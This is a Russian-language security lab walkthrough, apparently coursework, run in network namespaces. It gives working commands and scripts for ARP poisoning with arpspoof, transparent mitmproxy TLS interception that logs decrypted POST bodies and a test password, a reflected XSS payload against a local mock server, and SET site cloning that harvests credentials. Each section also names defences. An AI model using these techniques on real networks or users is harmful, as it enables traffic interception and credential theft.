# 2. Сетевые наблюдения — как сделать лабу руками

| Роль | IP | Терминал | Кто контролирует в реальном мире |
|---|---|---|---|
| Шлюз + интернет | `10.10.0.254` | T1 | **никто** — «мир»: чужой роутер, DHCP, чужие серверы |
| Атакующий | `10.10.0.66` | T2 | **только эта машина — твоя** |
| Жертва (бот) | `10.10.0.10` | T3 | обычный клиент: бот ходит на инсту и логинится |

Вся атака выполняется на T2. T1 — имитация «мира» (в 2.2 и 2.3 он ещё играет сервер-заглушку), T3 — имитация клиента.

## Инструменты (однократно, в VM)

```sh
apt-get install -y dsniff tcpdump mitmproxy curl openssl iputils-ping iptables python3-venv libatomic1 libnss3-tools
git clone --depth 1 https://github.com/trustedsec/social-engineer-toolkit.git /opt/set
python3 -m venv /tmp/set-venv && /tmp/set-venv/bin/pip install -r /opt/set/requirements.txt
python3 -m venv /tmp/pw && /tmp/pw/bin/pip install playwright && /tmp/pw/bin/playwright install --with-deps chromium
```

## Стенд (однократно; в реальном мире сеть уже существует)

```sh
# T1: очистить старое и построить bridge + два netns
ip netns del atk 2>/dev/null; ip netns del vic 2>/dev/null; ip link del lab2br 2>/dev/null
BR=lab2br; GW=10.10.0.254
ip link add $BR type bridge; ip addr add $GW/24 dev $BR; ip link set $BR up
for N in atk vic; do ip netns add $N; done
ip link add v-atk type veth peer name b-atk
ip link set v-atk netns atk; ip link set b-atk master $BR; ip link set b-atk up
ip link add v-vic type veth peer name b-vic
ip link set v-vic netns vic; ip link set b-vic master $BR; ip link set b-vic up
ip netns exec atk ip link set lo up; ip netns exec atk ip addr add 10.10.0.66/24 dev v-atk
ip netns exec atk ip link set v-atk up; ip netns exec atk ip route add default via $GW
ip netns exec vic ip link set lo up; ip netns exec vic ip addr add 10.10.0.10/24 dev v-vic
ip netns exec vic ip link set v-vic up; ip netns exec vic ip route add default via $GW

# роутинг и NAT (в реальности это делает роутер)
sysctl -w net.ipv4.ip_forward=1
iptables -t nat -A POSTROUTING -s 10.10.0.0/24 ! -o $BR -j MASQUERADE
iptables -I FORWARD 1 -i $BR -o eth0 -s 10.10.0.0/24 -j ACCEPT
iptables -I FORWARD 2 -i eth0 -o $BR -d 10.10.0.0/24 -m conntrack --ctstate RELATED,ESTABLISHED -j ACCEPT

# DNS: клиенту — имитация DHCP; себе — настройка своего хоста
mkdir -p /etc/netns/atk /etc/netns/vic
echo "nameserver 1.1.1.1" > /etc/netns/atk/resolv.conf
echo "nameserver 1.1.1.1" > /etc/netns/vic/resolv.conf
```

## Терминалы

```sh
# T1 — «мир» (нужен в 2.2 и 2.3)
colima ssh -- sudo -i
# T2 — атакующий
colima ssh -- sudo ip netns exec atk bash
# T3 — жертва
colima ssh -- sudo ip netns exec vic bash
```

---

## 2.1 Отравление ARP-кеша

**T2 — вся атака:**

```sh
sysctl -w net.ipv4.ip_forward=1
arpspoof -i v-atk -t 10.10.0.10 10.10.0.254 >/dev/null 2>&1 &
arpspoof -i v-atk -t 10.10.0.254 10.10.0.10 >/dev/null 2>&1 &
tcpdump -i v-atk -n icmp
```

*Примечание: arpspoof печатает каждый отправленный пакет — `>/dev/null 2>&1` убирает спам; для отчёта пишите в файл: `>/tmp/arp.log 2>&1`. Проверка, что жив: `pgrep -a arpspoof`.*

**T3 — жертва пользуется сетью** (её пакет создаёт ARP-запрос, атакующий отвечает подделкой):

```sh
ping -c 3 10.10.0.254
ip neigh show 10.10.0.254
```

Ожидаемо: `lladdr 92:15:dd:f7:8f:11` — MAC `v-atk` (сверка в T2: `ip link show v-atk`). В T2 tcpdump: `IP 10.10.0.10 > 10.10.0.254: ICMP echo request` — трафик жертвы идёт через атакующего.

Смысл: ARP не аутентифицирован; двух `arpspoof` достаточно для двустороннего MITM; `ip_forward` пересылает пакеты. Защита: DAI, DHCP snooping, port security.

Стоп: T2 `pkill arpspoof`.

---

## 2.2 arpspoof + mitmproxy: перехват к НАСТОЯЩЕЙ инсте + расшифрованный POST с паролем

Никаких своих серверов. Бот — автоматизированный браузер на машине, которая доверяет CA mitmproxy (как корпоративный ПК с TLS-прокси). Он открывает **настоящий** `https://www.instagram.com/` — и атакующий видит расшифрованный трафик к реальной инсте. Пароль бот вводит в форму на **реальном** тестовом полигоне `httpbin.org` — на чужую инсту мы его не отправляем, но перехват происходит до сервера: куда бы бот ни логинился, POST виден атакующему.

**T2 — логгер, отравление ARP, перехват:**

```sh
cat >/tmp/mitm-post.py <<'EOF'
from mitmproxy import http
seen = 0
def request(flow: http.HTTPFlow):
    global seen
    if "instagram" in flow.request.pretty_host and seen < 6:
        seen += 1
        print("DECRYPTED %s %s" % (flow.request.method, flow.request.pretty_url), flush=True)
    if flow.request.method == "POST":
        print("MITM_POST %s %s" % (flow.request.pretty_url, flow.request.get_text()), flush=True)
EOF

sysctl -w net.ipv4.ip_forward=1
sysctl -w net.ipv4.conf.all.send_redirects=0
arpspoof -i v-atk -t 10.10.0.10 10.10.0.254 >/dev/null 2>&1 &
arpspoof -i v-atk -t 10.10.0.254 10.10.0.10 >/dev/null 2>&1 &

iptables -t nat -A PREROUTING -i v-atk -p tcp --dport 443 -j REDIRECT --to-port 8080
mitmdump --mode transparent --listen-port 8080 --ssl-insecure -s /tmp/mitm-post.py
```

**T3 — машина бота доверяет CA mitmproxy** (как корпоративный ПК с TLS-прокси):

```sh
mkdir -p $HOME/.pki/nssdb
certutil -d sql:$HOME/.pki/nssdb -N --empty-password 2>/dev/null
certutil -d sql:$HOME/.pki/nssdb -A -t "C,," -n mitmproxy -i /root/.mitmproxy/mitmproxy-ca-cert.pem
```

**T3 — проверка кеша и подменённого сертификата** (подождать ~5 c после arpspoof):

```sh
ip neigh show 10.10.0.254
# 10.10.0.254 ... lladdr 92:15:dd:f7:8f:11   ← MAC атакующего

openssl s_client -connect www.instagram.com:443 -servername www.instagram.com </dev/null 2>/dev/null \
  | openssl x509 -noout -issuer -subject
# issuer=CN = mitmproxy, O = mitmproxy   ← сертификат отмолотил mitmproxy на лету
# subject=CN = *.www.instagram.com, O = "Meta Platforms, Inc."
```

**T3 — браузер-бот: настоящая инста + форма с паролем:**

```sh
cat >/tmp/bot-real.py <<'EOF'
from playwright.sync_api import sync_playwright
with sync_playwright() as p:
    b = p.chromium.launch(args=["--no-sandbox"])
    pg = b.new_page()
    # 1) the REAL instagram.com
    try:
        pg.goto("https://www.instagram.com/", timeout=30000, wait_until="domcontentloaded")
        print("INSTAGRAM_OPENED title=%r" % pg.title())
    except Exception as e:
        print("INSTAGRAM_REJECTED: %s" % str(e).replace("\n", " ")[:150])
    # 2) the bot submits a password into a form on a real test site
    try:
        pg.goto("https://httpbin.org/forms/post", timeout=30000, wait_until="domcontentloaded")
        pg.fill("input[name=custname]", "victim")
        pg.fill("textarea[name=comments]", "Hunter2!")
        pg.click("button")
        pg.wait_for_load_state()
        print("FORM_SENT url=%s" % pg.url)
    except Exception as e:
        print("FORM_REJECTED: %s" % str(e).replace("\n", " ")[:150])
    b.close()
EOF

env PLAYWRIGHT_BROWSERS_PATH=/home/nikitamorozov.guest/.cache/ms-playwright \
  /tmp/pw/bin/python /tmp/bot-real.py
```

Ожидаемо:

```text
INSTAGRAM_OPENED title='Instagram'
FORM_SENT url=https://httpbin.org/post
```

**Экран T2** — расшифрованный трафик бота: запросы к настоящей инсте и пароль из формы:

```text
DECRYPTED GET https://www.instagram.com/
MITM_POST https://httpbin.org/post ... custname=victim&...&comments=Hunter2%21
```

`Hunter2%21` — это `Hunter2!` (форма URL-кодирует `!`). Бот вошёл на настоящую инсту и отправил форму, ничего не заметив: подменённый сертификат для него «валиден», ведь его машина доверяет CA mitmproxy. mitmproxy сделал это сам: свой CA он создал при первом запуске (`ls -la /root/.mitmproxy/`), при каждом соединении копирует subject настоящего сертификата и отмолотил клон, подписанный своим ключом. Оригинальный ключ Instagram не нужен — подменяется цепочка доверия.

Сравнение с настоящим сертификатом инсты (в T1, напрямую, без атаки):

```sh
openssl s_client -connect www.instagram.com:443 -servername www.instagram.com </dev/null 2>/dev/null \
  | openssl x509 -noout -issuer -subject -dates
# issuer=... DigiCert ..., notBefore=Sep ... 2026 — выпущен давно
```

Разница глазами: настоящий подписан DigiCert, подменённый — `mitmproxy`.

**Граница атаки.** Живой человек в обычном браузере так не пройдёт: instagram.com в preload-списке Chrome и Firefox, и кнопки «довериться» нет (скриншоты реального Firefox: `private/ff-instagram.png` — «You can't add an exception to visit this site»; `private/ff-httpbin.png` — у обычного сайта кнопка «Accept the Risk» есть, и невнимательная жертва продолжит). Задание про бота — и бот с доверенным CA расшифровывается полностью: TLS защищает ровно до тех пор, пока клиент не принимает чужой сертификат.

**Стоп.** T2: `Ctrl-C`, затем:

```sh
iptables -t nat -D PREROUTING -i v-atk -p tcp --dport 443 -j REDIRECT --to-port 8080
pkill arpspoof
```

T3: `certutil -d sql:$HOME/.pki/nssdb -D -n mitmproxy`.

---

## 2.3 XSS на странице instagram.com

XSS на реальном Instagram проводить нельзя, поэтому T1 играет роль чужого сервера (в реальности — машина Instagram в чужом дата-центре; атакующий его не контролирует).

**T1 — «сервер Instagram» с уязвимым параметром `bio`:**

*Если сервер из 2.2 ещё работает — сначала остановите его: `pkill -f insta-clone.py`.*

```sh
echo "10.10.0.254 instagram.com" >> /etc/hosts   # имитация DNS

cat >/tmp/xss-site.py <<'EOF'
import http.server, ssl
from urllib.parse import unquote
PAGE=b"<html><body><h1>Instagram</h1></body></html>"
class H(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        if self.path.startswith("/profile"):
            bio = self.path.split("bio=", 1)[-1]
            body = ("<html><body><div>%s</div></body></html>" % unquote(bio)).encode()
        else:
            body = PAGE
        self.send_response(200)
        self.send_header("Content-Type", "text/html")
        self.end_headers()
        self.wfile.write(body)
    def log_message(self, *a): pass
httpd = http.server.ThreadingHTTPServer(("0.0.0.0", 443), H)
ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
ctx.load_cert_chain("/tmp/lab2site/cert.pem", "/tmp/lab2site/key.pem")
httpd.socket = ctx.wrap_socket(httpd.socket, server_side=True)
httpd.serve_forever()
EOF
python3 /tmp/xss-site.py
```

**T1, вторым запуском — браузер жертвы** (жертва открыла ссылку; Chromium ловит диалог):

```sh
cat >/tmp/xss-check.py <<'EOF'
from playwright.sync_api import sync_playwright
with sync_playwright() as p:
    b = p.chromium.launch(args=["--no-sandbox"])
    pg = b.new_page(ignore_https_errors=True)
    d = []
    pg.on("dialog", lambda x: (d.append(x.message), x.accept()))
    pg.goto("https://instagram.com/profile?bio=%3Cscript%3Ealert%281%29%3C/script%3E")
    pg.wait_for_timeout(1000)
    print("DIALOGS", d)
    b.close()
EOF
PLAYWRIGHT_BROWSERS_PATH=/home/nikitamorozov.guest/.cache/ms-playwright \
  /tmp/pw/bin/python /tmp/xss-check.py
```

Ожидаемо: `DIALOGS ['1']` — браузер жертвы исполнил `<script>alert(1)</script>`, потому что `bio` отражается в HTML без экранирования. Защита: кодирование вывода, CSP, `HttpOnly`.

Уборка (T1): `pkill -f xss-site.py`; `sed -i '\|10.10.0.254 instagram.com|d' /etc/hosts`.

---

## 2.4 setoolkit: фишинг

SET клонирует **реальный сайт из интернета** — свой сервер поднимать не нужно.

**T2 — SET:**

```sh
cd /opt/set
/tmp/set-venv/bin/python setoolkit
```

Меню:

```text
1  Social-Engineering Attacks
2  Website Attack Vectors
3  Credential Harvester Attack Method
2  Site Cloner
IP address for the POST back: 10.10.0.66
Enter the url to clone:       http://httpbin.org/forms/post
```

Дождаться: `Credential Harvester is running on port 80`.

**T3 — жертва открыла клон и заполняет форму:**

```sh
curl -sS -o /dev/null -w 'GET  -> %{http_code}\n' http://10.10.0.66/
curl -sS --http0.9 -o /dev/null -w 'POST -> %{http_code}\n' \
  -d 'custname=victim&custtel=123&custemail=victim@x.io&size=small&topping=cheese&time=12:00&comments=Hunter2!' \
  http://10.10.0.66/
```

**T2:** `Ctrl-C`, затем:

```sh
cat /opt/set/src/logs/harvester.log
```

Ожидаемо: все поля формы жертвы, в т.ч. `custemail=victim@x.io`, `comments=Hunter2!`. SET скачал чужую страницу и переписал `action` формы на хост атакующего. Защита: WebAuthn/passkeys, менеджер паролей (не заполнит чужой домен), обучение.

---

## Уборка после лабы

```sh
# T2
pkill arpspoof; pkill mitmdump; pkill -f setoolkit
iptables -t nat -D PREROUTING -i v-atk -p tcp --dport 443 -j REDIRECT --to-port 8080 2>/dev/null
# T1
pkill -f xss-site.py
# T3
ip neigh del 10.10.0.254 dev v-vic 2>/dev/null
# стенд целиком
ip netns del atk; ip netns del vic; ip link del lab2br
```
